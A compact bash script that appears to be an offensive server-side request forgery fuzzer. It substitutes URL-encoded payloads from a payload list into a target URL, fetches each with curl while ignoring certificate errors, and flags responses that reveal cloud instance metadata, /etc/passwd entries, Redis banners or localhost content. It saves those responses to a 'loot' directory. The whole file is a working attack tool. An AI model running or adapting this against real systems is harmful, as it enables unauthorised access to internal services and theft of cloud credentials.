#!/usr/bin/env bash
set -u; U=${1:?url-FUZZ}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
while read -r P; do
  E=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$P")
  B=$(curl -sk -m 20 "${U//FUZZ/$E}")
  grep -qiE 'ami-id|meta-data|root:|redis_version|ubuntu|127\.0\.0\.1' <<< "$B" && { echo "SSRF $P"; echo "$B" > "$L/ssrf-$(date +%H%M%S).txt"; } || echo "-    $P"
done < scripts/payloads/ssrf.txt
